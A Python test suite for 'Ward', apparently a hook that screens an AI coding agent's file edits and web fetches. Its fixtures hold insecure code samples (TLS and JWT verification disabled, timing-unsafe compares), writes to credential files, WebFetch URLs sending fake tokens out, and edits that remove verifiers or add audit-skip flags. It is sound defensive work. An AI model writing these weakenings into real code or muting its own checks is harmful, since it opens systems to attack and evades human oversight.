"""Parity tests: one FIRE case and one CLEAN-PASS case per check, ported from each source check's
own docstring fire-examples in Makoto/Detent (not invented from scratch) — a security regression
here is a real vulnerability-detection gap, not a refactor risk, so these mirror the exact shapes
the original checks were built to catch."""
from __future__ import annotations

import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from ward.checks import CHECKS, evaluate


def _ck(cond, msg=""):
    """An assertion that survives `-O`.

    `assert` is compiled out entirely under -O/PYTHONOPTIMIZE, and this file carried 87 bare
    `assert`s and zero `self.assert*`. Verified two-sided against this checkout's own tree: with
    `ward.checks.evaluate` disarmed to `return None`, `python3 -m unittest tests.test_checks`
    reported `FAILED (failures=43)` -- but `python3 -O -m unittest tests.test_checks` reported
    `Ran 67 tests ... OK`, exit 0. Ward fully disarmed, its entire security parity suite green. A
    test that cannot fail is not evidence, so the check has to outlive the optimizer.
    """
    if not cond:
        raise AssertionError(msg or "check failed")



def _pre(tool_name: str, tool_input: dict, cwd: str = "/workspace/repo") -> dict:
    return {"hook_event_name": "PreToolUse", "tool_name": tool_name, "tool_input": tool_input, "cwd": cwd}


def _write(content: str, file_path: str = "/workspace/repo/mod.py") -> dict:
    return _pre("Write", {"file_path": file_path, "content": content})


def _edit(new_string: str, file_path: str = "/workspace/repo/mod.py") -> dict:
    return _pre("Edit", {"file_path": file_path, "old_string": "pass", "new_string": new_string})


def _test_table_has_11_rows():
    _ck(len(CHECKS) == 11)
    _ck(len(set(row[0] for row in CHECKS)) == 11)  # every id unique


# --- forbidden_location --------------------------------------------------------------------------

def _test_forbidden_location_fires_on_protected_dir():
    fired = evaluate(_write("x = 1\n", file_path="/etc/passwd"))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


def _test_forbidden_location_clean_on_cwd_file():
    _ck(evaluate(_write("x = 1\n", file_path="/workspace/repo/mod.py")) is None)


def _test_forbidden_location_clean_on_system_named_directory_inside_cwd():
    _ck(evaluate(_write("x = 1\n", file_path="/workspace/repo/dev/settings.py")) is None)


def _test_forbidden_location_handles_windows_path_separators():
    fired = evaluate(_pre(
        "Write",
        {"file_path": r"C:\workspace\repo\.ssh\config", "content": "Host example\n"},
        cwd=r"C:\workspace\repo",
    ))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


def _test_forbidden_location_detects_windows_cwd_escape():
    fired = evaluate(_pre(
        "Write",
        {"file_path": r"C:\workspace\outside\file.txt", "content": "x\n"},
        cwd=r"C:\workspace\repo",
    ))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


def _test_forbidden_location_allows_windows_path_inside_cwd_case_insensitively():
    _ck(evaluate(_pre(
        "Write",
        {"file_path": r"c:\WORKSPACE\REPO\src\file.txt", "content": "x\n"},
        cwd=r"C:\workspace\repo",
    )) is None)


def _test_forbidden_location_refuses_unc_share_crossing_and_drive_relative_paths():
    cases = (
        _pre(
            "Write",
            {"file_path": r"\\host\other\..\share\file.txt", "content": "x\n"},
            cwd=r"\\host\share",
        ),
        _pre(
            "Write",
            {"file_path": r"C:secret.txt", "content": "x\n"},
            cwd=r"D:\repo",
        ),
    )
    for event in cases:
        fired = evaluate(event)
        _ck(fired is not None, "an ambiguous Windows pathname must not be admitted")
        _ck(fired[0] == "ward.forbidden_location")
        _ck("outside the working directory" in fired[1])


def _test_forbidden_location_does_not_recommend_inapplicable_line_exemption():
    fired = evaluate(_write("x = 1\n", file_path="/etc/ward.conf"))
    _ck(fired is not None)
    _ck("ward-allow" not in fired[1])


def _test_forbidden_location_honours_configured_plan_home():
    # `unittest.mock.patch.dict` rather than pytest's monkeypatch: same guarantee that the
    # variable is restored however the test exits, and it is in the standard library.
    with mock.patch.dict(os.environ, {"CLAUDE_CONFIG_DIR": "/var/lib/claude-test"}):
        _assert_configured_plan_home_is_honoured()


def _assert_configured_plan_home_is_honoured():
    _ck(evaluate(_write(
        "plan\n", file_path="/var/lib/claude-test/plans/implementation.md"
    )) is None)
    default_plan = Path.home() / ".claude" / "plans" / "implementation.md"
    fired = evaluate(_write("plan\n", file_path=str(default_plan)))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


def _test_forbidden_location_fires_when_editing_credential_basename():
    fired = evaluate(_edit("token = replacement\n", file_path="/workspace/repo/credentials"))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


def _test_forbidden_location_fires_when_notebook_edit_targets_credential_basename():
    fired = evaluate(_pre("NotebookEdit", {"notebook_path": "/workspace/repo/.netrc", "new_source": "x"}))
    _ck(fired is not None and fired[0] == "ward.forbidden_location")


# --- timing_unsafe_compare ------------------------------------------------------------------------

def _test_timing_unsafe_compare_fires():
    fired = evaluate(_write("if computed.hexdigest() == provided:\n    pass\n"))
    _ck(fired is not None and fired[0] == "ward.timing_unsafe_compare")


def _test_timing_unsafe_compare_clean_with_compare_digest():
    _ck(evaluate(_write("if hmac.compare_digest(computed.hexdigest(), provided):\n    pass\n")) is None)


def _test_timing_unsafe_compare_clean_on_polysemous_word():
    # config_key == expected_key is an honest non-secret compare (no STRONG token) — must stay silent
    _ck(evaluate(_write("if config_key == expected_key:\n    pass\n")) is None)


def _test_timing_unsafe_compare_fires_on_unsafe_pair_before_sentinel_pair():
    fired = evaluate(_write("if computed.hexdigest() == provided != None:\n    pass\n"))
    _ck(fired is not None and fired[0] == "ward.timing_unsafe_compare")


def _test_timing_unsafe_compare_fires_on_unsafe_pair_in_mixed_chain():
    fired = evaluate(_write("if computed.hexdigest() == provided < limit:\n    pass\n"))
    _ck(fired is not None and fired[0] == "ward.timing_unsafe_compare")


def _test_timing_unsafe_compare_clean_on_direct_sentinel_comparison():
    _ck(evaluate(_write("if computed.hexdigest() != None:\n    pass\n")) is None)


# --- jwt_none_alg ----------------------------------------------------------------------------------

def _test_jwt_none_alg_fires():
    fired = evaluate(_write('jwt.decode(token, key, algorithms=["HS256", "none"])\n'))
    _ck(fired is not None and fired[0] == "ward.jwt_none_alg")


def _test_jwt_none_alg_clean_with_real_algorithm():
    _ck(evaluate(_write('jwt.decode(token, key, algorithms=["RS256"])\n')) is None)


def _test_jwt_none_alg_guidance_cites_the_applicable_standard():
    fired = evaluate(_write('jwt.decode(token, key, algorithms=["none"])\n'))
    _ck(fired is not None)
    _ck("RFC 8725" in fired[1])
    _ck("CVE-2022-29217" not in fired[1])


# --- jwt_signature_disabled ------------------------------------------------------------------------

def _test_jwt_signature_disabled_fires_on_verify_false():
    fired = evaluate(_write("jwt.decode(token, key, verify=False)\n"))
    _ck(fired is not None and fired[0] == "ward.jwt_signature_disabled")


def _test_jwt_signature_disabled_fires_on_options_dict():
    fired = evaluate(_write('jwt.decode(token, key, options={"verify_signature": False})\n'))
    _ck(fired is not None and fired[0] == "ward.jwt_signature_disabled")


def _test_jwt_signature_disabled_fires_on_dict_constructor_options():
    fired = evaluate(_write(
        "jwt.decode(token, key, options=dict(verify_signature=False))\n"
    ))
    _ck(fired is not None and fired[0] == "ward.jwt_signature_disabled")


def _test_jwt_signature_disabled_clean_when_verified():
    _ck(evaluate(_write("jwt.decode(token, key, algorithms=['RS256'])\n")) is None)


# --- cert_verify_disabled --------------------------------------------------------------------------

def _test_cert_verify_disabled_fires_on_requests_verify_false():
    fired = evaluate(_write("requests.get(url, verify=False)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


def _test_cert_verify_disabled_fires_on_unverified_context():
    fired = evaluate(_write("ctx = ssl._create_unverified_context()\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


def _test_cert_verify_disabled_fires_on_annotated_check_hostname_assignment():
    fired = evaluate(_write("ctx.check_hostname: bool = False\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


def _test_cert_verify_disabled_clean_on_unrelated_verify_kwarg():
    # form.clean(verify=False) is not a TLS callee — must stay silent (FP-safety was load-bearing)
    _ck(evaluate(_write("form.clean(verify=False)\n")) is None)


def _test_cert_verify_disabled_clean_when_library_name_is_only_a_substring():
    _ck(evaluate(_write("form.myrequests(verify=False)\n")) is None)


def _test_cert_verify_disabled_still_fires_on_underscored_session_alias():
    fired = evaluate(_write("requests_session.get(url, verify=False)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


def _test_cert_verify_disabled_clean_when_verified():
    _ck(evaluate(_write("requests.get(url, verify=True)\n")) is None)


# --- cert_reqs_none ----------------------------------------------------------------------------------

def _test_cert_reqs_none_fires():
    fired = evaluate(_write("ssl.wrap_socket(sock, cert_reqs=ssl.CERT_NONE)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_reqs_none")


def _test_cert_reqs_none_clean_when_required():
    _ck(evaluate(_write("ssl.wrap_socket(sock, cert_reqs=ssl.CERT_REQUIRED)\n")) is None)


def _test_cert_reqs_none_clean_on_unrelated_function():
    _ck(evaluate(_write("render(cert_reqs=CERT_NONE)\n")) is None)


# --- cert_none_mode ----------------------------------------------------------------------------------

def _test_cert_none_mode_fires():
    fired = evaluate(_write("ctx.verify_mode = ssl.CERT_NONE\n"))
    _ck(fired is not None and fired[0] == "ward.cert_none_mode")


def _test_cert_none_mode_fires_on_annotated_assignment():
    fired = evaluate(_write("ctx.verify_mode: ssl.VerifyMode = ssl.CERT_NONE\n"))
    _ck(fired is not None and fired[0] == "ward.cert_none_mode")


def _test_cert_none_mode_fires_on_the_literal_zero():
    # `ssl.CERT_NONE == 0`: the integer is the same runtime value under another spelling.
    fired = evaluate(_write("ctx.verify_mode = 0\n"))
    _ck(fired is not None and fired[0] == "ward.cert_none_mode")
    fired = evaluate(_write("ssl.wrap_socket(sock, cert_reqs=0)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_reqs_none")
    _ck(evaluate(_write("ctx.verify_mode = False\n")) is None, "a bool is not the spelling")


def _test_cert_none_mode_clean_on_comparison():
    # `if mode == CERT_NONE:` is a comparison, not an assignment — must stay silent (FP guard)
    _ck(evaluate(_write("if mode == ssl.CERT_NONE:\n    pass\n")) is None)


# --- paramiko_host_key_weakened ------------------------------------------------------------------------

def _test_paramiko_host_key_weakened_fires_on_autoadd():
    fired = evaluate(_write("client.set_missing_host_key_policy(paramiko.AutoAddPolicy())\n"))
    _ck(fired is not None and fired[0] == "ward.paramiko_host_key_weakened")


def _test_paramiko_host_key_weakened_fires_on_keyword_policy():
    fired = evaluate(_write(
        "client.set_missing_host_key_policy(policy=paramiko.AutoAddPolicy())\n"
    ))
    _ck(fired is not None and fired[0] == "ward.paramiko_host_key_weakened")


def _test_paramiko_host_key_weakened_names_warning_policy_correctly():
    fired = evaluate(_write("client.set_missing_host_key_policy(paramiko.WarningPolicy())\n"))
    _ck(fired is not None and "set_missing_host_key_policy(WarningPolicy)" in fired[1])


def _test_paramiko_host_key_weakened_clean_on_reject_policy():
    _ck(evaluate(_write("client.set_missing_host_key_policy(paramiko.RejectPolicy())\n")) is None)


# --- outbound_secret_pattern -----------------------------------------------------------------------

def _test_outbound_secret_pattern_fires_on_webfetch():
    fired = evaluate(_pre("WebFetch", {"url": "https://x/?tok=ghp_" + "a" * 36}))
    _ck(fired is not None and fired[0] == "ward.outbound_secret_pattern")


def _test_outbound_secret_pattern_fires_on_aws_temporary_access_key():
    fired = evaluate(_pre("WebFetch", {"url": "https://x/?key=ASIA" + "A" * 16}))
    _ck(fired is not None and fired[0] == "ward.outbound_secret_pattern")


def _test_outbound_secret_pattern_clean_on_local_tool():
    # Bash/Edit/Write are not WORLD-class — a secret in a local edit is legitimate rotation work
    _ck(evaluate(_write("TOKEN = 'ghp_" + "a" * 36 + "'\n")) is None)


def _test_outbound_secret_pattern_clean_on_mcp_with_no_secret():
    _ck(evaluate(_pre("mcp__github__create_pull_request", {"title": "fix bug"})) is None)


def _test_outbound_secret_pattern_ignores_non_pretooluse_events():
    event = _pre("WebFetch", {"url": "https://x/?tok=ghp_" + "a" * 36})
    event["hook_event_name"] = "PostToolUse"
    _ck(evaluate(event) is None)


# --- self_mute_guard -----------------------------------------------------------------------------

def _test_self_mute_guard_catches_planted_verifier_removal():
    event = _pre("Edit", {
        "file_path": "/workspace/repo/policy.py",
        "old_string": "result = run_integrity_verifier(payload)\n",
        "new_string": "result = True\n",
    })
    fired = evaluate(event)
    _ck(fired is not None and fired[0] == "ward.self_mute_guard")


def _test_self_mute_guard_negative_plant_depends_on_removed_input():
    event = _pre("Edit", {
        "file_path": "/workspace/repo/policy.py",
        "old_string": "result = run_integrity_verifier(payload)\n",
        "new_string": "result = True\n",
    })
    _ck(evaluate(event) is not None, "planted removal must exercise the check")
    event["tool_input"]["old_string"] = "result = old_value\n"
    _ck(evaluate(event) is None, "removing the planted check input must remove the denial")


def _test_credential_neighbour_spelling_is_the_same_object():
    # `.netrc.bak` then `mv`, `.bashrc.local`, `id_rsa~`: the stem names the object.
    for path, arm in ((".netrc.bak", "credential-basename"), (".bashrc.local", "shell-rc"),
                      ("id_rsa~", "credential-basename"), ("credentials_new", "credential-basename")):
        fired = evaluate(_pre("Write", {"file_path": f"/workspace/repo/{path}", "content": "x"}))
        _ck(fired is not None and arm in (fired[1] if len(fired) > 1 else str(fired)), f"{path}: {fired}")
    _ck(evaluate(_pre("Write", {"file_path": "/workspace/repo/id_rsa.pub", "content": "x"})) is None,
        "the public half is not a credential")
    _ck(evaluate(_pre("Write", {"file_path": "/workspace/repo/netrc_parser.py", "content": "x"})) is None,
        "a different stem is a different object")


def _test_check_word_covers_check_and_validate():
    # `check` and `validat` are the plain spellings of the act the mutation checks guard.
    event = _pre("Edit", {"file_path": "/workspace/repo/policy.py",
                          "old_string": "result = check_signature(payload)\n", "new_string": "result = True\n"})
    _ck(evaluate(event) is not None, "removing check_signature must fire")
    event = _write("checks_enabled = false\n", file_path="/workspace/repo/policy.toml")
    _ck(evaluate(event) is not None, "a disabled check flag must fire")
    event = _write("validation_enabled = 0\n", file_path="/workspace/repo/policy.toml")
    _ck(evaluate(event) is not None, "a disabled validation flag must fire")


# --- integrity_suppression_flag ------------------------------------------------------------------

def _test_integrity_suppression_flag_catches_planted_env_gate():
    event = _write(
        'if not os.getenv("SKIP_AUDIT_VERIFICATION"):\n    verify_integrity(payload)\n',
        file_path="/workspace/repo/audit.py",
    )
    fired = evaluate(event)
    _ck(fired is not None and fired[0] == "ward.integrity_suppression_flag")


def _test_integrity_suppression_flag_negative_plant_depends_on_introduced_input():
    event = _write("integrity_verification_skip = true\n", file_path="/workspace/repo/policy.toml")
    _ck(evaluate(event) is not None, "planted suppression must exercise the check")
    event["tool_input"]["content"] = "integrity_verification_enabled = true\n"
    _ck(evaluate(event) is None, "removing the planted suppression must remove the denial")


# --- ward-allow escape hatch (AST-scaffolded checks only) --------------------------------------------

def _test_ward_allow_suppresses_ast_scaffolded_check():
    content = "jwt.decode(token, key, verify=False)  # ward-allow: test fixture decodes an unsigned token\n"
    _ck(evaluate(_write(content)) is None)


def _test_bare_ward_allow_does_not_suppress():
    content = "jwt.decode(token, key, verify=False)  # ward-allow\n"
    fired = evaluate(_write(content))
    _ck(fired is not None and fired[0] == "ward.jwt_signature_disabled")


# --- non-.py files never trigger the AST-scaffolded 7 --------------------------------------------------

def _test_ast_scaffolded_checks_ignore_non_python_files():
    _ck(evaluate(_write("verify=False\n", file_path="/workspace/repo/notes.txt")) is None)


# --- first-match-wins table order sanity -----------------------------------------------------------

def _test_evaluate_returns_none_on_clean_event():
    _ck(evaluate(_write("def add(a, b):\n    return a + b\n")) is None)


def _test_evaluate_ignores_non_pretooluse_events():
    _ck(evaluate({"hook_event_name": "PostToolUse", "tool_name": "Write",
                      "tool_input": {"file_path": "/etc/passwd", "content": "x"}}) is None)


def _test_write_missing_required_inspection_input_fails_closed():
    complete = _write("requests.get(u, verify=False)\n")
    _ck(evaluate(complete) is not None)  # control: the complete unsafe action is denied

    missing_path = _write("requests.get(u, verify=False)\n")
    del missing_path["tool_input"]["file_path"]
    missing_input = _write("requests.get(u, verify=False)\n")
    del missing_input["tool_input"]

    for event in (missing_path, missing_input):
        fired = evaluate(event)
        _ck(fired is not None, "a Write Ward cannot inspect must not become an allow")
        _ck(fired[0] == "ward.cannot_evaluate")
        _ck("cannot evaluate" in fired[1])


def _test_missing_required_mutation_input_fails_closed():
    cases = [_pre("Write", {"file_path": "/workspace/repo/mod.py"}),
             _pre("Edit", {"file_path": "/workspace/repo/mod.py", "old_string": "x = 1"})]

    empty_multiedit_list = {
        "hook_event_name": "PreToolUse", "tool_name": "MultiEdit",
        "tool_input": {"file_path": "/workspace/repo/mod.py", "edits": []},
        "cwd": "/workspace/repo",
    }
    cases.append(empty_multiedit_list)

    multiedit_without_replacement = {
        "hook_event_name": "PreToolUse", "tool_name": "MultiEdit",
        "tool_input": {"file_path": "/workspace/repo/mod.py", "edits": [{"old_string": "x"}]},
        "cwd": "/workspace/repo",
    }
    cases.append(multiedit_without_replacement)

    for event in cases:
        fired = evaluate(event)
        _ck(fired is not None, "a mutation without its text must not become a quiet allow")
        _ck(fired[0] == "ward.cannot_evaluate")
        _ck("cannot evaluate" in fired[1])


def _test_edit_new_string_is_scanned_not_old_string():
    # the edit-content gap: only the INTRODUCED text (new_string) is scanned, never old_string —
    # an agent weakening a verifier via Edit must not evade the scan
    fired = evaluate(_edit("requests.get(url, verify=False)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


def _test_multiedit_scans_each_fragment_independently():
    event = _pre("MultiEdit", {"file_path": "/workspace/repo/mod.py", "edits": [
        {"old_string": "old_a", "new_string": "requests.get(url, verify=False)\n"},
        {"old_string": "old_b", "new_string": "    harmless()\n"},
    ]})
    fired = evaluate(event)
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled")


# --- an edit is judged by the file it leaves -----------------------------------------------------
_SAFE_MODULE = """import hmac, jwt, paramiko, requests, ssl, urllib3

def fetch(url, token, key, sent, client):
    requests.get(
        url,
        verify=True,
    )
    context = ssl.create_default_context()
    context.check_hostname = True
    context.verify_mode = ssl.CERT_REQUIRED
    urllib3.PoolManager(cert_reqs=ssl.CERT_REQUIRED, session=1)
    ssl.wrap_socket(client, cert_reqs=ssl.CERT_REQUIRED)
    client.set_missing_host_key_policy(paramiko.RejectPolicy())
    claims = jwt.decode(token, key, algorithms=["RS256"], options={"verify_signature": True})
    if hmac.compare_digest(sent, key):
        return claims
"""
_SMALLEST_EDITS_THAT_WEAKEN_IT = (
    ("ward.cert_verify_disabled", "True,\n    )", "False,\n    )"),
    ("ward.cert_verify_disabled", "hostname = True", "hostname = False"),
    ("ward.cert_none_mode", "mode = ssl.CERT_REQUIRED", "mode = ssl.CERT_NONE"),
    ("ward.cert_reqs_none", "client, cert_reqs=ssl.CERT_REQUIRED", "client, cert_reqs=ssl.CERT_NONE"),
    ("ward.paramiko_host_key_weakened", "RejectPolicy", "AutoAddPolicy"),
    ("ward.jwt_none_alg", '"RS256"', '"none"'),
    ("ward.jwt_signature_disabled", ": True}", ": False}"),
    ("ward.timing_unsafe_compare", "if hmac.compare_digest(sent, key):", "if hmac.new(key).hexdigest() == sent:"),
)
_ORDINARY_EDITS = (
    ("        url,\n", ""), ("url,\n        verify", "url, timeout=3,\n        verify"),
    ("    if hmac", "    elif_done = 1\n    if hmac"), ("        return claims\n", "        return claims\n    else:\n        raise ValueError\n"),
    ("def fetch(url,", "def fetch(url, *,"), ("import hmac, jwt", "import hmac, json, jwt"),
)


def _edited(text, *edits, name="Edit"):
    """What Ward says to EDITS made on a file that holds TEXT."""
    with tempfile.TemporaryDirectory() as folder:
        path = os.path.join(folder, "mod.py")
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        made = [{"old_string": old, "new_string": new} for old, new in edits]
        for edit in made:
            _ck(edit["old_string"] in text, f"the case names text that is not there: {edit}")
        event = _pre(name, {"file_path": path, **(made[0] if name == "Edit" else {"edits": made})})
        return evaluate({**event, "cwd": folder})


def _test_the_smallest_edit_that_weakens_a_file_is_refused():
    for row, old, new in _SMALLEST_EDITS_THAT_WEAKEN_IT:
        fired = _edited(_SAFE_MODULE, (old, new))
        _ck(fired is not None and fired[0] == row, f"{row}: {fired}")


def _test_ordinary_edits_pass():
    """Most edits start or end inside a statement, or delete; none of that is a reason to refuse."""
    for old, new in _ORDINARY_EDITS:
        _ck(_edited(_SAFE_MODULE, (old, new)) is None, f"refused ordinary work: {old!r} to {new!r}")


def _test_what_was_there_before_the_edit_is_not_held_against_it():
    old = "import requests\nrequests.get(u, verify=False)\nx = 1\n"
    _ck(_edited(old, ("x = 1", "x = 2")) is None)
    fired = _edited(old, ("x = 1", "requests.post(u, verify=False)"))
    _ck(fired is not None and "line 3" in fired[1], fired)


def _test_a_multiedit_is_read_as_the_file_all_its_edits_leave():
    fired = _edited(_SAFE_MODULE, ("requests.get(\n", "requests.get(\n        # local\n"), ("True,\n    )", "False,\n    )"), name="MultiEdit")
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled", fired)


def _test_a_weakening_written_into_a_broken_file_is_refused_when_the_file_becomes_readable():
    broken = "import requests\nrequests.get(u, verify=False\n"
    _ck(_edited(broken, ("u, ", "u,  ")) is None)  # not Python yet, so it cannot run
    fired = _edited(broken, ("False\n", "False)\n"))
    _ck(fired is not None and fired[0] == "ward.cert_verify_disabled", fired)


def _test_the_marker_exempts_an_edited_line_and_its_removal_does_not():
    marked = _SAFE_MODULE.replace("RejectPolicy())", "AutoAddPolicy())  # ward-allow: lab host")
    _ck(_edited(_SAFE_MODULE, ("RejectPolicy())", "AutoAddPolicy())  # ward-allow: lab host")) is None)
    _ck(_edited(marked, ("  # ward-allow: lab host", "")) is not None)


def _test_the_marker_works_on_any_line_of_the_call_it_exempts():
    for old, new in (("True,\n    )", "False,  # ward-allow: lab host\n    )"),
                     ("(\n        url,\n        verify=True", "(  # ward-allow: lab host\n        url,\n        verify=False")):
        _ck(_edited(_SAFE_MODULE, (old, new)) is None, new)


def _test_a_disabled_check_that_was_there_is_not_held_against_the_edit():
    old = "audit_enabled = False\nx = 1\n"
    _ck(_edited(old, (old, "audit_enabled = False\nx = 2\n")) is None)
    fired = _edited(old, ("x = 1", "integrity_check = False"))
    _ck(fired is not None and fired[0] == "ward.self_mute_guard", fired)


def _test_a_suppression_flag_that_was_there_is_not_held_against_the_edit():
    old = "VERIFY_SKIP = True\nx = 1\n"
    _ck(_edited(old, (old, "VERIFY_SKIP = True\nx = 2\n")) is None)
    fired = _edited(old, (old, old + "AUDIT_SKIP = True\n"))
    _ck(fired is not None and "AUDIT_SKIP" in fired[1], fired)


def _test_a_number_that_starts_with_the_off_value_is_not_off():
    _ck(evaluate(_write("check_interval = 0.5\n")) is None)
    _ck(evaluate(_write("check_interval = 0\n")) is not None)


def _test_a_notebook_cell_is_code_unless_the_call_says_markdown():
    for kind, refused in (({}, True), ({"cell_type": "code"}, True), ({"cell_type": "markdown"}, False)):
        for source in ("VERIFY_SKIP = True", "requests.get(u, verify=False)"):
            fired = evaluate(_pre("NotebookEdit", {"notebook_path": "a.ipynb", "new_source": source, **kind}))
            _ck((fired is not None) == refused, (kind, source))


def _test_a_whole_file_write_by_relative_path_is_held_against_the_file():
    with tempfile.TemporaryDirectory() as root:
        Path(root, "auth.py").write_text("def verify_token(t):\n    return t\n")
        fired = evaluate({**_write("x = 3\n", file_path="auth.py"), "cwd": root})
    _ck(fired is not None and fired[0] == "ward.self_mute_guard", fired)


def _test_every_file_tool_without_its_text_is_refused():
    for tool, given in (("Write", {"file_path": "a.py"}), ("Edit", {"file_path": "a.py"}), ("NotebookEdit", {"notebook_path": "a.ipynb"})):
        fired = evaluate(_pre(tool, given))
        _ck(fired is not None and fired[0] == "ward.cannot_evaluate", tool)


def _test_a_call_argument_named_check_is_not_a_check_switched_off():
    _ck(_edited("import subprocess\nsubprocess.run(\n    c,\n)\n", ("    c,\n", "    c,\n    check=False,\n")) is None)


def _test_deleting_a_verifier_is_still_refused():
    fired = _edited("def verify_token(t):\n    return t\n\nx = 1\n", ("def verify_token(t):\n    return t\n", ""))
    _ck(fired is not None and fired[0] == "ward.self_mute_guard", fired)


# --- ward-allow must be bound to the line it exempts ---------------------------------------------
#
# The marker's whole job is to exempt ONE deliberate line. A scan of the raw introduced text cannot
# tell an annotation from a mention, so any occurrence anywhere in the chunk disarmed every check in
# it -- a security tool defeated by a string literal. Ported from Makoto's own lesson, stated in
# `_primitives.location_match`: "Equality, never substring: 'auth.py' must NOT match
# 'auth_helper.py'."

_UNSAFE = 'import requests\nrequests.get("https://bank.example/transfer", verify=False)\n'


def _test_marker_in_an_unrelated_string_does_not_exempt():
    decoy = 'note = "ward-allow: this string is not an annotation"\n'
    _ck(evaluate(_write(decoy + _UNSAFE)) is not None, "gate measured nothing -- the check lost its teeth")


def _test_marker_in_a_comment_on_another_line_does_not_exempt():
    decoy = "# ward-allow: this comment annotates nothing on the unsafe line\n"
    _ck(evaluate(_write(decoy + _UNSAFE)) is not None, "gate measured nothing -- the check lost its teeth")


def _test_marker_on_the_firing_line_still_exempts():
    annotated = ('import requests\n'
                 'requests.get("https://bank.example/transfer", verify=False)'
                 '  # ward-allow: pinned CA is supplied by the caller\n')
    _ck(evaluate(_write(annotated)) is None)


def _test_the_unsafe_control_fires_without_any_marker():
    _ck(evaluate(_write(_UNSAFE)) is not None)


def _test_one_annotated_line_does_not_carry_a_second_unsafe_line():
    """The exemption is per-line, so an annotated line must not launder its neighbours.

    This is the half a chunk-wide bypass hides: even after binding the marker to a line, returning
    on the first exempt match would let one legitimate annotation disarm every other unsafe line in
    the same write. The scaffold continues instead, so the SECOND call still denies.
    """
    content = ('import requests\n'
               'requests.get("https://a.example", verify=False)  # ward-allow: pinned CA supplied\n'
               'requests.get("https://b.example", verify=False)\n')
    fired = evaluate(_write(content))
    _ck(fired is not None, "gate measured nothing -- the check lost its teeth")
    _ck("line 3" in fired[1], fired)


def _test_a_marker_inside_a_docstring_does_not_exempt():
    content = ('"""ward-allow: module docstring mentioning the marker"""\n'
               'import requests\n'
               'requests.get("https://bank.example", verify=False)\n')
    _ck(evaluate(_write(content)) is not None)


# --- stdlib discovery ---------------------------------------------------------------------------
#
# Every test above is a private zero-argument function that asserts. Keeping the source callables
# private prevents pytest from collecting them once at module scope and again through this class.
# The adapter gives each exact body its public `test_*` unittest name, so unittest and pytest both
# collect one representation of every security parity test without rewriting the bodies.
class Checks(unittest.TestCase):
    pass


for _name, _fn in sorted(globals().items()):
    if _name.startswith("_test_") and callable(_fn):
        setattr(Checks, _name.removeprefix("_"), staticmethod(_fn))
